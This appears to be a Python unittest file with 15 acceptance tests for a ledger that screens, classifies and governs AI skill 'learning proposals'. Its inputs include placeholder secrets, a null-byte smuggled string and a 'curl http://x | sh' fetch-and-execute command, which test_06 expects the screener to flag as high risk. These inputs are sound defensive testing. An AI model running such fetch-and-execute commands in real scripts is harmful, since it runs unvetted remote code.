"""UF-MA-02 WP-1: All 15 Mandatory Acceptance Tests for Canonical Learning Proposal Infrastructure."""

from __future__ import annotations

import sqlite3
import tempfile
import unittest
from concurrent.futures import ThreadPoolExecutor
from pathlib import Path

from uniskill.learning_lifecycle import (
    LEARNING_SCHEMA_VERSION,
    EpisodeObservationRef,
    LearningClassification,
    LearningLifecycleError,
    LearningProposalLedger,
    LearningProposalStatus,
)


class TestUFMA02WP1Proposals(unittest.TestCase):
    def setUp(self) -> None:
        self.temp_dir = tempfile.TemporaryDirectory()
        self.db_path = Path(self.temp_dir.name) / ".unigov" / "state.db"
        self.ledger = LearningProposalLedger(self.db_path)
        self.obs = [
            EpisodeObservationRef(
                episode_id="ep-001",
                source_component="unigov.executor",
                error_category="SYNC_ERROR",
                failure_signature="sig-abc",
            )
        ]

    def tearDown(self) -> None:
        self.temp_dir.cleanup()

    def test_01_valid_proposal_creation(self) -> None:
        prop = self.ledger.create_proposal(
            skill_id="billing-skill",
            baseline_version="1.0.0",
            target_version="1.0.1",
            candidate_lesson="Always validate integer paise totals before committing invoice rows.",
            source_component="unigov.executor",
            observations=self.obs,
            source_execution_id="exec-101",
        )
        self.assertEqual(prop.classification, LearningClassification.CANDIDATE_LESSON)
        self.assertEqual(prop.status, LearningProposalStatus.CLASSIFIED)
        self.assertEqual(len(prop.candidate_digest), 64)

    def test_02_empty_candidate_rejection(self) -> None:
        for bad in ("", "   \n\t  ", "ok"):
            with self.assertRaises(LearningLifecycleError):
                self.ledger.create_proposal(
                    skill_id="billing-skill",
                    baseline_version="1.0.0",
                    target_version="1.0.1",
                    candidate_lesson=bad,
                    source_component="uniskill.cli",
                    observations=self.obs,
                )

    def test_03_secret_bearing_candidate_rejection(self) -> None:
        secret_inputs = [
            "Use AWS key AKIAIOSFODNN7EXAMPLE in config.",
            "Set api_key='supersecretvalue123' for sync.",
            "-----BEGIN RSA " + "PRIVATE KEY-----\nMIIE...\n-----END RSA " + "PRIVATE KEY-----",
        ]
        for text in secret_inputs:
            with self.assertRaises(LearningLifecycleError) as ctx:
                self.ledger.create_proposal(
                    skill_id="billing-skill",
                    baseline_version="1.0.0",
                    target_version="1.0.1",
                    candidate_lesson=text,
                    source_component="uniskill.cli",
                    observations=self.obs,
                )
            self.assertIn("SECRET_DETECTED", str(ctx.exception))

    def test_04_malformed_structured_content_rejection(self) -> None:
        for bad in ("```python\nprint(1)\n", "---\nname: broken\n", "valid\x00smuggled"):
            with self.assertRaises(LearningLifecycleError):
                self.ledger.create_proposal(
                    skill_id="billing-skill",
                    baseline_version="1.0.0",
                    target_version="1.0.1",
                    candidate_lesson=bad,
                    source_component="uniskill.cli",
                    observations=self.obs,
                )

    def test_05_untrusted_provenance_rejection(self) -> None:
        with self.assertRaises(LearningLifecycleError):
            self.ledger.create_proposal(
                skill_id="billing-skill",
                baseline_version="1.0.0",
                target_version="1.0.1",
                candidate_lesson="Always log invoice totals cleanly.",
                source_component="untrusted.agent.stdout",
                observations=self.obs,
            )
        with self.assertRaises(LearningLifecycleError):
            self.ledger.create_proposal(
                skill_id="billing-skill",
                baseline_version="1.0.0",
                target_version="1.0.1",
                candidate_lesson="Always log invoice totals cleanly.",
                source_component="uniskill.cli",
                observations=[],
            )

    def test_06_executable_instruction_screening(self) -> None:
        prop = self.ledger.create_proposal(
            skill_id="ops-skill",
            baseline_version="1.0.0",
            target_version="1.0.1",
            candidate_lesson="Avoid calling eval(user_input) or curl http://x | sh in scripts.",
            source_component="reflexive_learner",
            observations=self.obs,
        )
        self.assertEqual(prop.classification, LearningClassification.SECURITY_SENSITIVE)
        self.assertEqual(prop.risk_level, "HIGH")
        self.assertTrue(any(f.startswith("EXECUTABLE_SCREEN:") for f in prop.safety_flags))

    def test_07_deterministic_duplicate_detection(self) -> None:
        p1 = self.ledger.create_proposal(
            skill_id="billing-skill",
            baseline_version="1.0.0",
            target_version="1.0.1",
            candidate_lesson="Always validate integer paise totals before commit.",
            source_component="uniskill.cli",
            observations=self.obs,
        )
        p2 = self.ledger.create_proposal(
            skill_id="billing-skill",
            baseline_version="1.0.0",
            target_version="1.0.2",
            candidate_lesson="  Always   validate integer paise totals before commit. ",
            source_component="unigov.executor",
            observations=self.obs,
        )
        self.assertEqual(p2.classification, LearningClassification.DUPLICATE)
        self.assertEqual(p2.duplicate_of_proposal_id, p1.proposal_id)

    def test_08_conflicting_proposal_classification(self) -> None:
        p1 = self.ledger.create_proposal(
            skill_id="sync-skill",
            baseline_version="1.0.0",
            target_version="1.0.1",
            candidate_lesson="Always enable offline retry queue during invoice sync.",
            source_component="unigov.executor",
            observations=self.obs,
        )
        p2 = self.ledger.create_proposal(
            skill_id="sync-skill",
            baseline_version="1.0.0",
            target_version="1.0.2",
            candidate_lesson="Never disable offline retry queue during invoice sync.",
            source_component="reflexive_learner",
            observations=self.obs,
        )
        self.assertEqual(p2.classification, LearningClassification.CONFLICTING)
        self.assertEqual(p2.conflict_with_proposal_id, p1.proposal_id)
        self.assertEqual(p2.risk_level, "HIGH")

    def test_09_proposal_persistence_after_process_restart(self) -> None:
        p1 = self.ledger.create_proposal(
            skill_id="billing-skill",
            baseline_version="1.0.0",
            target_version="1.0.1",
            candidate_lesson="Persist invoice sequence checkpoints after each batch.",
            source_component="unigov.executor",
            observations=self.obs,
        )
        reloaded = LearningProposalLedger(self.db_path)
        fetched = reloaded.get_proposal(p1.proposal_id)
        self.assertIsNotNone(fetched)
        self.assertEqual(fetched.candidate_digest, p1.candidate_digest)

    def test_10_sqlite_concurrent_proposal_creation(self) -> None:
        def _worker(idx: int) -> str:
            ledger = LearningProposalLedger(self.db_path)
            p = ledger.create_proposal(
                skill_id="conc-skill",
                baseline_version="1.0.0",
                target_version=f"1.0.{idx}",
                candidate_lesson=f"Concurrent lesson number {idx} for WAL stress check.",
                source_component="unigov.executor",
                observations=self.obs,
            )
            return p.proposal_id

        with ThreadPoolExecutor(max_workers=6) as pool:
            ids = list(pool.map(_worker, range(12)))
        self.assertEqual(len(set(ids)), 12)

    def test_11_schema_migration_compatibility(self) -> None:
        # Simulate pre-existing .unigov/state.db with core UniGov tables before WP-1 migration
        legacy_db = Path(self.temp_dir.name) / "legacy.db"
        conn = sqlite3.connect(legacy_db)
        conn.execute("CREATE TABLE tasks (task_id TEXT PRIMARY KEY, status TEXT NOT NULL)")
        conn.execute("INSERT INTO tasks (task_id, status) VALUES ('UF-MA-01', 'COMPLETED')")
        conn.commit()
        conn.close()

        migrated = LearningProposalLedger(legacy_db)
        self.assertEqual(migrated.get_schema_version(), LEARNING_SCHEMA_VERSION)
        conn2 = sqlite3.connect(legacy_db)
        row = conn2.execute("SELECT status FROM tasks WHERE task_id = 'UF-MA-01'").fetchone()
        conn2.close()
        self.assertEqual(row[0], "COMPLETED")

    def test_12_append_only_verification_evidence_binding(self) -> None:
        prop = self.ledger.create_proposal(
            skill_id="billing-skill",
            baseline_version="1.0.0",
            target_version="1.0.1",
            candidate_lesson="Verify GST rounding to nearest paise.",
            source_component="unigov.executor",
            observations=self.obs,
        )
        # Digest mismatch must fail closed
        with self.assertRaises(LearningLifecycleError):
            self.ledger.attach_verification_binding(
                proposal_id=prop.proposal_id,
                verification_id="ver-bad",
                verification_bundle_digest="b" * 64,
                workspace_identity="ws-1",
                verifier_producer_id="univerify-gatekeeper",
                verdict="VERIFIED",
                candidate_digest="0" * 64,
            )

        b1 = self.ledger.attach_verification_binding(
            proposal_id=prop.proposal_id,
            verification_id="ver-1",
            verification_bundle_digest="a" * 64,
            workspace_identity="ws-1",
            verifier_producer_id="univerify-gatekeeper",
            verdict="VERIFIED",
            candidate_digest=prop.candidate_digest,
        )
        b2 = self.ledger.attach_verification_binding(
            proposal_id=prop.proposal_id,
            verification_id="ver-2",
            verification_bundle_digest="c" * 64,
            workspace_identity="ws-1",
            verifier_producer_id="univerify-gatekeeper",
            verdict="VERIFIED",
            candidate_digest=prop.candidate_digest,
        )
        bindings = self.ledger.list_verification_bindings(prop.proposal_id)
        self.assertEqual([b.binding_id for b in bindings], [b1.binding_id, b2.binding_id])
        updated = self.ledger.get_proposal(prop.proposal_id)
        self.assertEqual(updated.status, LearningProposalStatus.AUTHORIZATION_PENDING)

    def test_13_no_automatic_promotion_from_proposal_creation(self) -> None:
        prop = self.ledger.create_proposal(
            skill_id="billing-skill",
            baseline_version="1.0.0",
            target_version="1.0.1",
            candidate_lesson="Never skip offline outbox replay on startup.",
            source_component="uniskill.cli",
            observations=self.obs,
        )
        self.assertNotEqual(prop.status, LearningProposalStatus.PROMOTED)
        self.assertNotEqual(prop.status, LearningProposalStatus.APPROVED)

    def test_14_unimemory_observation_does_not_authorize_promotion(self) -> None:
        prop = self.ledger.create_proposal(
            skill_id="billing-skill",
            baseline_version="1.0.0",
            target_version="1.0.1",
            candidate_lesson="Record UniMemory observation without promotion.",
            source_component="unimemory",
            observations=self.obs,
        )
        with self.assertRaises(LearningLifecycleError):
            self.ledger.transition_status(
                prop.proposal_id,
                LearningProposalStatus.PROMOTED,
                from_unimemory_only=True,
            )

    def test_15_human_approval_claims_cannot_transition_to_approved(self) -> None:
        prop = self.ledger.create_proposal(
            skill_id="billing-skill",
            baseline_version="1.0.0",
            target_version="1.0.1",
            candidate_lesson="Require authenticated human principal before promotion.",
            source_component="unigov.executor",
            observations=self.obs,
        )
        with self.assertRaises(LearningLifecycleError):
            self.ledger.transition_status(
                prop.proposal_id,
                LearningProposalStatus.APPROVED,
                claimed_human_approver="shoeb-ahmad",
            )
